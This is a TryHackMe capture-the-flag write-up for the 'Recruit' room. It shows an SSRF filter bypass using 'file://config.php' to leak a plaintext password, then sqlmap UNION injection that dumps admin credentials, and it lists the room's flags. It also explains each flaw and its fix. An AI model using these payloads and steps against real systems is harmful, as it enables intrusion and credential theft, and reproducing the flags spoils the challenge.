---
tags:
  - CTF
  - TryHackMe
  - writeup
  - ssrf
  - ssrf-bypass
  - sqli
  - union-injection
  - sqlmap
  - information-disclosure
  - php
  - credential-harvesting
difficulty: Easy
platform: TryHackMe
date: 2026-05-01
status: Pwned ✅
flags:
  user: THM{LOGGED_IN_USER}
  admin: THM{LOGGED_IN_ADM1N1}
---

# Recruit — TryHackMe

---

## Summary

Recruit is a PHP-based recruitment portal running on Apache 2.4.41 with MySQL on the backend and phpMyAdmin exposed. The attack chain begins with discovering an SSRF endpoint (`file.php?cv=`) documented in the application's own API FAQ page. A mail log left in an open directory reveals the HR username and confirms that credentials are stored in `config.php`. Bypassing the SSRF filter using `file://config.php` (relative path) instead of `file:///` (absolute path) leaks the HR password. After authenticating as HR, a search parameter on the dashboard is exploited via UNION-based SQL injection to dump the admin credentials from the `recruit_db.users` table.

---

## Flags

| Flag | Value |
|------|-------|
| HR flag | `THM{LOGGED_IN_USER}` |
| Admin flag | `THM{LOGGED_IN_ADM1N1}` |

---

## Enumeration

```
# /etc/hosts
<IP>    recruit.thm
```

```bash
nmap -sC -sV -p- <IP>
# 22/tcp - OpenSSH 8.2p1 Ubuntu
# 53/tcp - ISC BIND 9.16.1
# 80/tcp - Apache 2.4.41 (PHP, PHPSESSID cookie)
```

Port 53 (DNS) is unusual on a web server. Zone transfers and queries all returned REFUSED, so DNS turned out to be a red herring for this room.

```bash
gobuster dir -u http://recruit.thm/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
# Key findings:
# api.php        (200) - API FAQ page with SSRF endpoint docs
# config.php     (200) - Empty response (0 bytes, but contains PHP)
# dashboard.php  (302) - Redirects to login
# file.php       (200) - SSRF endpoint
# mail/          (301) - Open directory with mail.log
# phpmyadmin/    (301) - phpMyAdmin 4.9.5deb2
# sitemap.xml    (200) - Site map with comments hinting at internal docs
```

The `api.php` page contains an FAQ accordion revealing the SSRF endpoint:

```
/file.php?cv=<URL>
```

The `/mail/` directory has open listing with `mail.log` exposed.

```bash
curl "http://recruit.thm/mail/mail.log"
```

The mail log contains an internal email from HR Operations to IT Support confirming:
- HR username is `hr`
- HR credentials are stored in `config.php`
- Admin credentials are stored in the database only

---

## Step 1 — SSRF Filter Bypass to Read config.php

The `file.php?cv=` parameter fetches content server-side. Testing reveals two distinct error messages that map out the filter logic:

| Input | Response |
|-------|----------|
| `file:///etc/passwd` | `Access denied` |
| `http://127.0.0.1/` | `Only local files are allowed` |
| `php://filter/...` | `Only local files are allowed` |
| `/etc/passwd` (bare path) | `Only local files are allowed` |
| `http://recruit.thm/config.php` | `Only local files are allowed` |

The filter blocks:
- `file:///` (absolute path with scheme)
- `http://` to any localhost variant (127.0.0.1, localhost, [::1], 0x7f000001, etc.)
- PHP wrappers (`php://filter`, `data://`, `expect://`)
- Bare absolute paths
- Internal hostnames (recruit-server, recruit.local)

The bypass is `file://` with a **relative path** instead of an absolute one:

```bash
curl "http://recruit.thm/file.php?cv=file://config.php"
```

This returns the full PHP source of `config.php`:

```php
$HR_PASSWORD = 'hrpassword123';
```

> [!tip] **SSRF Filter Bypass: Relative vs Absolute Paths**
> When a filter blocks `file:///` (three slashes = absolute path), try `file://` with a relative path like `file://config.php`. PHP's `file_get_contents()` resolves relative paths from the script's working directory, and many filters only pattern-match against `file:///`.

> [!note] **Error Message Differentiation**
> Two distinct error messages ("Access denied" vs "Only local files are allowed") indicate two separate filter checks. Mapping which inputs trigger which error helps you understand the filter's structure and find gaps between the checks.

---

## Step 2 — HR Login and Dashboard Access

```bash
# Login as HR
curl -s -X POST "http://recruit.thm/index.php" \
  -d "username=hr&password=hrpassword123&login=" \
  -c cookies.txt -L

curl -s -b cookies.txt "http://recruit.thm/dashboard.php"
```

The dashboard displays:
- HR Flag: `THM{LOGGED_IN_USER}`
- A candidate table with 4 entries (Alice Johnson, Bob Smith, Charlie Brown, Diana Prince)
- A search form using GET parameter: `dashboard.php?search=`

---

## Step 3 — SQL Injection on Search Parameter

The search parameter queries the candidates table and is vulnerable to SQL injection. sqlmap confirms UNION-based injection with 4 columns:

```bash
sqlmap -u "http://recruit.thm/dashboard.php?search=test" \
  --cookie="PHPSESSID=<SESSION>" \
  --dbs --batch
# Databases: information_schema, mysql, performance_schema, phpmyadmin, recruit_db, sys
```

```bash
sqlmap -u "http://recruit.thm/dashboard.php?search=test" \
  --cookie="PHPSESSID=<SESSION>" \
  -D recruit_db --tables --batch
# Tables: candidates, users
```

```bash
sqlmap -u "http://recruit.thm/dashboard.php?search=test" \
  --cookie="PHPSESSID=<SESSION>" \
  -D recruit_db -T users --dump --batch
```

| id | username | password |
|----|----------|----------|
| 1 | admin | `admin@001admin` |

> [!warning] **Session Cookies Expire**
> If sqlmap starts returning redirects to the login page, your PHP session has expired. Re-authenticate and update the `--cookie` value.

---

## Step 4 — Admin Login

```bash
curl -s -X POST "http://recruit.thm/index.php" \
  -d "username=admin&password=admin@001admin&login=" \
  -c admin_cookies.txt -L

curl -s -b admin_cookies.txt "http://recruit.thm/dashboard.php"
# Admin Flag: THM{LOGGED_IN_ADM1N1}
```

---

## Attack Chain Summary

```
Port 80 → api.php FAQ reveals /file.php?cv= SSRF endpoint
→ /mail/mail.log leaks username "hr" + confirms creds in config.php
→ SSRF bypass: file://config.php (relative path) reads config
→ HR creds: hr / hrpassword123
→ Login as HR → HR flag
→ dashboard.php?search= → UNION SQLi (4 columns)
→ Dump recruit_db.users → admin / admin@001admin
→ Login as admin → Admin flag
```

---

## Key Concepts

**Server-Side Request Forgery (SSRF)**

SSRF occurs when a web application fetches content from a URL supplied by the user without adequate validation. The `file.php?cv=` endpoint was designed to retrieve candidate CVs from external sources but could be abused to read local files. SSRF filters often focus on blocking well-known localhost addresses and common schemes, but miss edge cases like relative paths or unusual URL formats. The fix is server-side allowlisting of permitted URL patterns rather than blacklisting dangerous ones.

**SSRF Filter Evasion via Relative Paths**

The filter in this application checked for `file:///` (with three forward slashes, indicating an absolute path) but did not account for `file://` with a relative path. In PHP, `file_get_contents('file://config.php')` resolves the path relative to the script's working directory (typically `/var/www/html/`). This is a common oversight in blacklist-based SSRF protections. The underlying issue is that blacklists are inherently fragile because they must enumerate every dangerous pattern rather than defining what is safe.

**Information Disclosure via Mail Logs**

Leaving application logs in web-accessible directories is a recurring vulnerability. The `mail.log` file contained an internal email that disclosed a valid username, confirmed where credentials were stored, and revealed the application's credential management strategy. This type of operational information dramatically reduces an attacker's search space and guides exploitation priorities.

**UNION-Based SQL Injection**

UNION injection works by appending a second SELECT query to the original, combining results into the same response table. The attacker must first determine the number of columns in the original query (4 in this case) for the UNION to succeed. Once aligned, arbitrary data from other tables can be injected into the response. This vulnerability existed because the search parameter was concatenated directly into the SQL query rather than using parameterized queries (prepared statements).

**Defense-in-Depth Failure**

This application failed at multiple layers: the SSRF filter was bypassable, credentials were stored in plaintext in a PHP file, the search parameter lacked parameterized queries, phpMyAdmin was publicly exposed, and mail logs were web-accessible. Any single fix along this chain would have broken the attack path. This illustrates why defense-in-depth matters: each layer assumes the others may fail.

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `gobuster` | Directory and file brute-forcing |
| `curl` | HTTP request crafting and SSRF testing |
| `dig` | DNS zone transfer and record enumeration |
| `sqlmap` | Automated SQL injection detection and exploitation |
| `hydra` | Login brute-forcing (attempted, not needed) |

---

## Lessons Learned

1. **Map filter behavior before brute-forcing bypasses.** The two distinct error messages ("Access denied" for `file:///` and "Only local files are allowed" for `http://`) revealed that two separate checks existed. Understanding the filter architecture made it possible to find the gap between them rather than blindly spraying payloads.

2. **Always check for open directories and log files.** The `/mail/mail.log` file was the key that unlocked the entire attack chain. It provided the username, confirmed the credential storage location, and described the application's security posture. Directory listings and log files are low-effort, high-reward enumeration targets.

3. **Relative paths bypass absolute path filters.** When `file:///` is blocked, try `file://` with a relative filename. Many SSRF filters only check for absolute path patterns and miss relative path resolution. This applies broadly: any time a filter is blacklist-based, think about what encoding, format, or path variation it might not cover.

4. **Authenticated surfaces often have weaker input validation.** The login form resisted SQL injection (likely using prepared statements), but the search parameter on the authenticated dashboard was fully injectable. Developers sometimes apply stricter security controls to public-facing inputs and relax validation on authenticated endpoints, assuming those users are trusted.

5. **Plaintext credential storage is a compounding risk.** Storing the HR password in `config.php` meant a single file-read vulnerability exposed valid credentials. Combined with the SSRF, this turned a file disclosure into full application compromise. Credentials should be hashed and stored in a database, never in application configuration files.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `gobuster` | Directory and file brute-forcing |
| `curl` | HTTP request crafting and SSRF testing |
| `dig` | DNS zone transfer and record enumeration |
| `sqlmap` | Automated SQL injection detection and exploitation |
| `hydra` | Login brute-forcing (attempted, not needed) |
| `nsupdate` | DNS dynamic update attempt (failed, NOTAUTH) |
| Firefox | Browser-based SSRF testing and manual login |

---

*TryHackMe — Recruit | Pwned*
